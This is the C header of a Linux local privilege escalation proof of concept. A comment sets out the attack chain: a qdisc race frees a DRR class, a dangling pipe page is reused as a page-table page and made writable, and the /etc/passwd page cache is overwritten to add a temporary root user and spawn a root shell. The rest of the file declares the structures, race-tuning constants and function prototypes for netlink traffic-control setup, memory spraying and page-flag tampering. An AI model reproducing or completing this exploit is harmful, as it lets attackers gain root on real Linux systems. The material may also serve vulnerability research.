#pragma once

/*
 * Linux local privilege escalation PoC.
 *
 * The exploit pins and frees a live DRR class via a cross-TXQ qdisc race,
 * reclaims a dangling pipe page as a file-backed PTE page, flips the PTE
 * writable with Dirty Pageflags, and overwrites the /etc/passwd page cache
 * to create a temporary uid-0 user.  A pre-userns helper authenticates via
 * su and restores the original /etc/passwd before spawning a root shell.
 */
#define _GNU_SOURCE
#include <arpa/inet.h>
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <limits.h>
#include <net/if.h>
#include <net/if_arp.h>
#include <poll.h>
#include <pthread.h>
#include <sched.h>
#include <stdarg.h>
#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/uio.h>
#include <sys/resource.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <signal.h>
#include <linux/futex.h>
#include <sys/stat.h>
#include <sys/sysinfo.h>
#include <sys/time.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#include <linux/gen_stats.h>
#include <linux/if_ether.h>
#include <linux/if_link.h>
#include <linux/if_addr.h>
#include <linux/neighbour.h>
#include <linux/if_packet.h>
#include <linux/netlink.h>
#include <linux/pkt_cls.h>
#include <linux/pkt_sched.h>
#include <linux/rtnetlink.h>
#include <linux/tc_act/tc_skbedit.h>
#include <linux/veth.h>
#include <linux/ethtool.h>
#include <linux/sockios.h>
#include <linux/virtio_net.h>
#include <linux/tcp.h>
#include <linux/ip.h>

/* Fallbacks for older libc/kernel UAPI headers. */
#ifndef NLM_F_ACK_TLVS
#define NLM_F_ACK_TLVS 0x200
#endif
#ifndef NLMSGERR_ATTR_MSG
#define NLMSGERR_ATTR_MSG 1
#endif
#ifndef MAP_FIXED_NOREPLACE
#define MAP_FIXED_NOREPLACE 0x100000
#endif

#define TX "dnrtx"
#define RX "dnrrx"
#define MQ_HANDLE      0x00300000U
#define MQ_CLASS_TXQ0  0x00300001U
#define MQ_CLASS_TXQ1  0x00300002U
#define X_HANDLE       0x00020000U
#define X_CLASS        0x00020001U
#define X_GUARD_CLASS  0x00020002U
#define Z_HANDLE       0x00030000U
#define Z_CLASS        0x00030001U
#define Z_GUARD_CLASS  0x00030002U
#define NEST_HANDLE    0x00050000U
#define NEST_CLASS     0x00051451U
#define W_TX "wtxtx"
#define W_RX "wtxrx"
#define W_HANDLE       0x00040000U
#define W_CLASS        0x00040001U
#define W_GUARD_CLASS  0x00040002U
#define MAX_WORKERS 64U
#define MAX_CPUS 16
#define REF_TSC_HZ 4100000000ULL
#define DIRTY_SPRAY_SLOT 230ULL
#define DIRTY_SPRAY_PUDS 2
#define DIRTY_SPRAY_PMDS 512
#define DIRTY_SPRAY_WAVES 5
#define DIRTY_SPRAY_WAVE_BASES (DIRTY_SPRAY_PUDS * (DIRTY_SPRAY_PMDS - 1))
#define DIRTY_SPRAY_MAX (DIRTY_SPRAY_WAVE_BASES * DIRTY_SPRAY_WAVES)

struct route {
	int fd;
	uint32_t seq;
};

struct request {
	struct nlmsghdr n;
	union {
		struct tcmsg tc;
		struct ifinfomsg link;
	} u;
	unsigned char space[8192];
};

struct gate {
	pthread_mutex_t mutex;
	pthread_cond_t cond;
	bool go;
	bool abort;
};

struct worker {
	struct route route;
	struct gate *gate;
	pthread_t thread;
	unsigned int number;
	int index;
	volatile int started;
};

struct qstats {
	uint32_t qlen;
	bool have;
};

static inline int clamp_int(int v, int lo, int hi)
{
	return v < lo ? lo : (v > hi ? hi : v);
}

static inline uint64_t clamp_u64(uint64_t v, uint64_t lo, uint64_t hi)
{
	return v < lo ? lo : (v > hi ? hi : v);
}

/* Scaled race parameters that affect timing and queue shaping. */
struct opts {
	unsigned int workers;
	unsigned int max_attempts;
	unsigned int lead_ms;
	unsigned int x_delay1_us;
	unsigned int x_target_count;
	unsigned int x_gso_payload;
	unsigned int x_gso_size;
	unsigned int x_chain_count;
	unsigned int x_chain_payload;
	unsigned int x_target_start_us;
	unsigned int x_delete_start_us;
	unsigned int x_gso_prio;
};

/* Shared state and timestamps for the runner/target/delete timing race. */
struct xctx {
	int index;
	int w_index;
	unsigned char w_dst[ETH_ALEN], w_src[ETH_ALEN];
	unsigned char dst[ETH_ALEN];
	unsigned char src[ETH_ALEN];
	volatile int runner_ready, runner_go, runner_entered;
	volatile int target_ready;
	volatile int del_ready;
	volatile int stop;
	uint64_t t_runner_enter, t_runner_end;
	uint64_t t_target_start, t_target_end;
	uint64_t t_del_start, t_del_ret, t_create_end;
	unsigned long long target_sent, target_err;
	int del_ret;
	int create_ret;
};

struct wg_run {
	int index;
	int priority;
	int cpu;
	unsigned int payload;
	unsigned int gso_size;
	unsigned int count;
	unsigned int errors;
	unsigned char dst[ETH_ALEN], src[ETH_ALEN];
	volatile int ready, go, entered;
};

struct frag_ctx {
	int fd_ns1;
	int *tp_r;
	int pad_r;
	int pad_len;
	int linear_len;
	unsigned int count;
	volatile int ready, go, done;
	unsigned long long sent, errors;
	int cpu;
};

struct trig_ctx {
	int index;
	unsigned char dst[ETH_ALEN], src[ETH_ALEN];
	volatile int ready, go;
	volatile unsigned long long sent, errs;
	unsigned long long max_packets;
	uint64_t duration_us;
	unsigned int gap_us;
};

struct tail_watch {
	int w_index;
	volatile int *go;
	unsigned int trig_qlen;
	volatile int ready;
};

struct dirty_fspray_ctx {
	int role;
	int stride;
	int start;
	int end;
	volatile int ready;
	volatile int go;
	volatile int done;
	pthread_t thread;
};

struct pre_ctx {
	int cpu;
	uintptr_t base;
	int wave;
	int npages;
};

extern int g_chk_fd[2];
extern const struct opts opt;
extern int g_ncpu;
extern int g_dirty_base_count;
extern int g_dirty_wave_bases;
extern char g_dirty_target_path[PATH_MAX];
extern char g_dirty_exec_path[PATH_MAX];
extern char g_dirty_shell_path[PATH_MAX];
extern uint64_t g_tsc_hz;

enum log_level { LOG_STEP, LOG_OK, LOG_WARN, LOG_FAIL };

void log_msg(int level, const char *fmt, ...)
	__attribute__((format(printf, 2, 3)));

#define log_step(...) log_msg(LOG_STEP, __VA_ARGS__)
#define log_ok(...)   log_msg(LOG_OK, __VA_ARGS__)
#define log_warn(...) log_msg(LOG_WARN, __VA_ARGS__)
#define log_fail(...) log_msg(LOG_FAIL, __VA_ARGS__)
void fatal(const char *what);
void hold_forever(const char *msg);
int prepare_dirty_pageflags_target(void);
void msleep(unsigned int ms);
uint64_t now_us(void);
uint64_t wait_until_us(uint64_t target);
void request_tc(struct request *r, unsigned int type, unsigned int flags, int index, uint32_t handle, uint32_t parent);
struct rtattr *add_attr(struct request *r, unsigned int type, const void *data, size_t size);
struct rtattr *nest_start(struct request *r, unsigned int type);
void add_string(struct request *r, unsigned int type, const char *s);
void end_nest(struct request *r, struct rtattr *nest);
int route_open(struct route *nl);
ssize_t receive(struct route *nl, void *buffer, size_t capacity);
int parse_ack(const struct nlmsghdr *h, char *ext, size_t extlen);
int transact(struct route *nl, struct request *r);
void write_proc(const char *path, const char *text, bool optional);
void private_namespaces(void);
int create_veth_pair(struct route *nl, const char *name, const char *peer_name, int queues);
int create_veth(struct route *nl, int queues);
int link_up(struct route *nl, int index, const char *label);
int get_mac(const char *name, unsigned char mac[ETH_ALEN]);
int del_root_quiet(struct route *nl, int index);
int del_qdisc_parent_quiet(struct route *nl, int index, uint32_t parent, uint32_t handle);
int create_mq_root(struct route *nl, int index);
int create_drr_qdisc(struct route *nl, int index, uint32_t parent, uint32_t handle, const char *label);
int create_qdisc_kind(struct route *nl, int index, uint32_t parent, uint32_t handle, unsigned int flags, const char *kind, const char *label);
int link_drr_qdisc_replace(struct route *nl, int index, uint32_t parent, uint32_t handle, const char *label);
int create_drr_class_q(struct route *nl, int index, uint32_t qdisc_handle, uint32_t classid, unsigned int flags, uint32_t quantum, const char *label, bool log_ok);
int create_drr_class(struct route *nl, int index, uint32_t qdisc_handle, uint32_t classid, unsigned int flags, const char *label, bool log_ok);
int delete_drr_class(struct route *nl, int index, uint32_t qdisc_handle, uint32_t classid);
int add_matchall_classid(struct route *nl, int index, uint32_t qdisc_handle, uint32_t classid, unsigned int prio, const char *label);
int setup_egress_qm(struct route *nl, int index, unsigned int queue);
int setup_egress_mark(struct route *nl, int index, uint32_t mark, const char *label);
int read_tclass_stats(struct route *nl, int index, uint32_t qdisc_handle, uint32_t classid, struct qstats *out);
int retention_attempt(struct route *nl, int index, unsigned int attempt, unsigned int lead_us);
int change_qdisc_stab(struct route *nl, int index, uint32_t parent, uint32_t handle, int overhead, const char *label);
int write_text_file(const char *path, const char *text);
int set_link_txqlen(struct route *nl, int index, uint32_t qlen, const char *label);
int ethtool_set_tso(const char *name, int enable);
uint16_t ip_checksum(const void *data, size_t len);
int pin_cpu(int cpu);
void init_cpu_map(void);
int cpu_for_role(int role);
void calibrate_tsc(void);
void scaled_sleep_us(unsigned int ref_us);
void tsc_spin_ref_us(unsigned int ref_us);
uint64_t get_available_mem_mb(void);
int open_raw_pkt_proto(int index, int priority, int vnet_hdr, unsigned short proto);
int setup_forwarding(struct route *nl, int w_index, int dnrrx_index, int *fd_ns1_out, int *intx_idx_out, int *sndx_idx_out, unsigned char intx_mac[ETH_ALEN]);
void promote_unmovable_pages(size_t bytes);
int dirty_fspray_start(int nslots, int wave);
void dirty_fspray_wake_join(int nslots);
int try_dirty_pageflags(int *tp_r, int *tp_w, unsigned int frag_count, int chk_r, int chk_w, int wave);
int cc_to_dirty(struct route *nl, int index, int peer_index, const unsigned char tx_mac[ETH_ALEN], const unsigned char rx_mac[ETH_ALEN]);
int main(void);
